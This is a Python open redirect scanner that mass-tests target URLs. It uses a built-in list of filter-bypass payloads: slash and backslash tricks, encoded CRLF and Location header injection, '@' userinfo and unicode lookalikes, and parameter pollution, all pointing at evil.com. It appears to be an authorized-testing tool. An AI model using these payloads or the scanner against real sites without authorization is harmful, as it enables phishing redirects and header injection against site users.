
import argparse
import concurrent.futures
import re
import sys
import os
from urllib.parse import urlsplit, urlunsplit, parse_qsl, urlencode

import requests

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from colors import vuln, warn, info

requests.packages.urllib3.disable_warnings()

DEFAULT_TIMEOUT = 8
FUZZ_MARK = "FUZZ"
DEFAULT_TARGET_DOMAIN = "evil.com"

SPECIAL_SCHEMES = {"http", "https", "ftp", "ws", "wss"}


def resolved_host(location, base_url):
    if not location:
        return None

    norm = location.replace('\\', '/')

    m = re.match(r'^([a-zA-Z][a-zA-Z0-9+.\-]*):(.*)$', norm, re.DOTALL)
    if m:
        scheme, rest = m.group(1).lower(), m.group(2)
        if scheme not in SPECIAL_SCHEMES:
            return None
        rest_stripped = rest.lstrip('/')
        authority = re.match(r'^([^/?#]*)', rest_stripped).group(1)
        return _validate_authority_host(authority)

    if norm.startswith('//'):
        rest_stripped = norm.lstrip('/')
        authority = re.match(r'^([^/?#]*)', rest_stripped).group(1)
        return _validate_authority_host(authority)

    base_host = urlsplit(base_url).hostname
    return base_host.lower() if base_host else None


_FORBIDDEN_HOST_CHARS = set('\x00\t\n\r #/:<>?@[\\]^|')


def _validate_authority_host(authority):
    if '@' in authority:
        authority = authority.rsplit('@', 1)[1]
    host = authority.split(':')[0]
    if not host:
        return None

    decoded = _percent_decode_once(host)

    if any(c in _FORBIDDEN_HOST_CHARS for c in decoded):
        return None

    if not re.match(r'^[a-zA-Z0-9.\-]+$', decoded):
        return None

    return decoded.lower()


def _percent_decode_once(s):
    out = []
    i = 0
    while i < len(s):
        if s[i] == '%' and i + 2 < len(s) + 1 and re.match(r'^[0-9a-fA-F]{2}$', s[i+1:i+3]):
            out.append(chr(int(s[i+1:i+3], 16)))
            i += 3
        else:
            out.append(s[i])
            i += 1
    return ''.join(out)

COMMON_PARAMS = [
    "url", "u", "uri", "path", "next", "target", "redirect", "redir",
    "redirect_uri", "redirect_url", "redirectUrl", "return", "return_to",
    "returnTo", "return_url", "return_path", "dest", "destination",
    "continue", "continue_url", "checkout_url", "go", "goto", "out",
    "view", "link", "to", "forward", "forward_url", "callback",
    "data", "site", "image_url", "domain", "success", "success_url",
    "r", "rurl", "navigation", "window", "load_url", "file", "val",
    "validate", "action", "action_url", "window_url", "reference",
    "page", "feed", "host", "html", "port", "windowurl", "service",
]

HPP_PARAMS = ["next", "url", "redirect", "return", "dest", "target", "continue"]


def gen_bypass_payloads(target_domain, host=None):
    payloads = [
        f"https://{target_domain}",
        f"http://{target_domain}",
        f"//{target_domain}",
        f"//{target_domain}/",
        f"////{target_domain}",
        f"/////{target_domain}",
        f"https:{target_domain}",
        f"https:/{target_domain}",
        f"/\\{target_domain}",
        f"\\/{target_domain}",
        f"\\/\\/{target_domain}",
        f"/\\/{target_domain}",
        f".{target_domain}",
        f"/https://{target_domain}",
        f"/http://{target_domain}",
        f"/%09/{target_domain}",
        f"/%0d%0a/{target_domain}",
        f"/%5c{target_domain}",
        f"/%5c%5c{target_domain}",
        f"//{target_domain}%00.trusted.com",
        f"//{target_domain}%00",
        f"//{target_domain}\u3002",
        f"\uFF0F\uFF0F{target_domain}",
        f"https://trusted.com@{target_domain}",
        f"https://trusted.com%40{target_domain}",
        f"https://{target_domain}?trusted.com",
        f"https://{target_domain}#trusted.com",
        f"/trusted.com/{target_domain}",
        f"/http://trusted.com/{target_domain}",
        f"/..//{target_domain}",
        f"/../https://{target_domain}",
        f"%0d%0aLocation:%20https://{target_domain}",
        f"%0d%0a/{target_domain}",
    ]

    if host:
        payloads.append(f"https://{host}.{target_domain}")
        payloads.append(f"//{host}.{target_domain}")
        payloads.append(f"https://{host}%2523.{target_domain}")

    return payloads


def load_payloads(path, target_domain, host=None):
    if not path:
        return gen_bypass_payloads(target_domain, host)
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        lines = [l.strip() for l in f if l.strip()]
    return lines or gen_bypass_payloads(target_domain, host)


def build_query_candidates(parts, existing_qs, payloads):
    redirect_like = [k for k in existing_qs if k.lower() in COMMON_PARAMS]
    param_pool = redirect_like if redirect_like else COMMON_PARAMS

    for param in param_pool:
        for p in payloads:
            new_qs = dict(existing_qs)
            new_qs[param] = p
            new_query = urlencode(new_qs)
            candidate = urlunsplit(
                (parts.scheme, parts.netloc, parts.path, new_query, parts.fragment)
            )
            yield candidate, p, f"query:{param}"


def build_path_candidates(parts, payloads):
    base = urlunsplit((parts.scheme, parts.netloc, parts.path.rstrip("/"), "", ""))
    for p in payloads:
        yield f"{base}/{p}", p, "path:append"
        yield f"{base}/redirect/{p}", p, "path:/redirect/"


def build_hpp_candidates(parts, existing_qs, payloads, host):
    if not host:
        return
    for param in HPP_PARAMS:
        for p in payloads[:5]:
            new_qs = [(k, v) for k, v in existing_qs.items() if k != param]
            new_qs.append((param, f"https://{host}"))
            new_qs.append((param, p))
            new_query = urlencode(new_qs)
            candidate = urlunsplit(
                (parts.scheme, parts.netloc, parts.path, new_query, parts.fragment)
            )
            yield candidate, p, f"hpp:{param}"


def build_candidate_urls(url, payloads, host=None):
    if FUZZ_MARK in url:
        for p in payloads:
            yield url.replace(FUZZ_MARK, p), p, "FUZZ"
        return

    parts = urlsplit(url)
    existing_qs = dict(parse_qsl(parts.query, keep_blank_values=True))

    yield from build_query_candidates(parts, existing_qs, payloads)
    yield from build_path_candidates(parts, payloads)
    yield from build_hpp_candidates(parts, existing_qs, payloads, host)


def is_external(base_url, location):
    host = resolved_host(location, base_url)
    if not host:
        return False
    base_host = urlsplit(base_url).hostname
    return base_host is not None and host != base_host.lower()


def test_candidate(candidate_url, payload, technique, session, timeout, target_domain, any_external, base_netloc):
    try:
        resp = session.get(
            candidate_url,
            allow_redirects=False,
            timeout=timeout,
            verify=False,
            headers={"User-Agent": "Mozilla/5.0 (OpenRedirectScanner)"},
        )
    except requests.RequestException:
        return None

    location = resp.headers.get("Location", "")

    def check(loc):
        if not loc:
            return False
        host = resolved_host(loc, candidate_url)
        if not host:
            return False
        if target_domain.lower() in host:
            return True
        if any_external and is_external(candidate_url, loc):
            return True
        return False

    vulnerable = False
    if resp.status_code in (300, 301, 302, 303, 307, 308) and check(location):
        vulnerable = True
    elif resp.status_code in (300, 301, 302, 303, 307, 308) and location:
        try:
            resp2 = session.get(
                candidate_url,
                allow_redirects=True,
                timeout=timeout,
                verify=False,
                headers={"User-Agent": "Mozilla/5.0 (OpenRedirectScanner)"},
            )
            final_host = (urlsplit(resp2.url).hostname or "").lower()
            base_host = (urlsplit(candidate_url).hostname or "").lower()
            if final_host and (
                target_domain.lower() in final_host
                or (any_external and final_host != base_host)
            ):
                vulnerable = True
                location = resp2.url
        except requests.RequestException:
            pass

    return {
        "url": candidate_url,
        "technique": technique,
        "payload": payload,
        "status": resp.status_code,
        "location": location,
        "vulnerable": vulnerable,
    }


def scan_url(base_url, payloads, threads, timeout, target_domain, any_external, host, verbose=False, session_factory=None):
    print(info(f"\n[*] Scanning: {base_url}"))
    session = (session_factory or requests.Session)()
    results = []
    base_netloc = urlsplit(base_url).netloc

    candidates = list(build_candidate_urls(base_url, payloads, host))
    total = len(candidates)
    print(info(f"[*] {total} requests to send"))

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as executor:
        futures = [
            executor.submit(
                test_candidate, c, p, tech, session, timeout, target_domain, any_external, base_netloc
            )
            for c, p, tech in candidates
        ]
        done = 0
        for future in concurrent.futures.as_completed(futures):
            done += 1
            res = future.result()
            if res is None:
                if verbose:
                    print(warn(f"  ({done}/{total}) [ERROR        ] request failed"))
                continue
            results.append(res)
            if verbose:
                status_label = "VULNERABLE   " if res["vulnerable"] else "NOT DETECTED "
                line = (
                    f"  ({done}/{total}) [{status_label}] technique={res['technique']:<10} "
                    f"payload={res['payload']}"
                )
                print(vuln(line) if res["vulnerable"] else line)
            elif res["vulnerable"]:
                print(vuln(f"  [VULNERABLE] technique={res['technique']} payload={res['payload']}"))
                print(vuln(f"      -> {res['url']}"))
                print(vuln(f"      -> Location/final: {res['location']}"))

    if not any(r["vulnerable"] for r in results):
        print(warn("  [-] No open redirect found"))
    return results


def main():
    parser = argparse.ArgumentParser(
        description="Open Redirect scanner with filter-bypass techniques. "
        "Use only on targets you're authorized to test."
    )
    parser.add_argument("-d", "--url", help="Single target URL")
    parser.add_argument("-l", "--list", help="File with list of target URLs (one per line)")
    parser.add_argument("--payload-file", help="Custom payload file (one payload per line)")
    parser.add_argument("-o", "--output", help="Save results to file")
    parser.add_argument("-t", "--threads", type=int, default=10, help="Concurrent threads (default 10)")
    parser.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT, help="Request timeout seconds")
    parser.add_argument(
        "--target-domain",
        default=DEFAULT_TARGET_DOMAIN,
        help=f"Marker domain injected in payloads (default: {DEFAULT_TARGET_DOMAIN}). Use a domain you control.",
    )
    parser.add_argument(
        "--any-external",
        action="store_true",
        help="Also flag redirects to ANY external domain, not just --target-domain.",
    )
    parser.add_argument(
        "--no-whitelist-trick",
        action="store_true",
        help="Disable the 'target-host.evil.com' whitelist-bypass payload variant.",
    )

    args = parser.parse_args()

    if not args.url and not args.list:
        parser.print_help()
        sys.exit(1)

    targets = []
    if args.url:
        targets.append(args.url.strip())
    if args.list:
        with open(args.list, "r", encoding="utf-8", errors="ignore") as f:
            targets.extend([l.strip() for l in f if l.strip()])

    all_results = []
    for target in targets:
        host = None
        if not args.no_whitelist_trick and FUZZ_MARK not in target:
            host = urlsplit(target).netloc.split(":")[0]
        payloads = load_payloads(args.payload_file, args.target_domain, host)
        all_results.extend(
            scan_url(target, payloads, args.threads, args.timeout, args.target_domain, args.any_external, host)
        )

    if args.output:
        with open(args.output, "w", encoding="utf-8") as f:
            for r in all_results:
                if r["vulnerable"]:
                    f.write(
                        f"[VULNERABLE] {r['url']} | technique={r['technique']} | "
                        f"payload={r['payload']} | location={r['location']}\n"
                    )
        print(f"\n[*] Results saved to {args.output}")

    total_vulns = sum(1 for r in all_results if r["vulnerable"])
    print(f"\n[*] Scan complete. {total_vulns} potential open redirect(s) found across {len(targets)} target(s).")


if __name__ == "__main__":
    main()
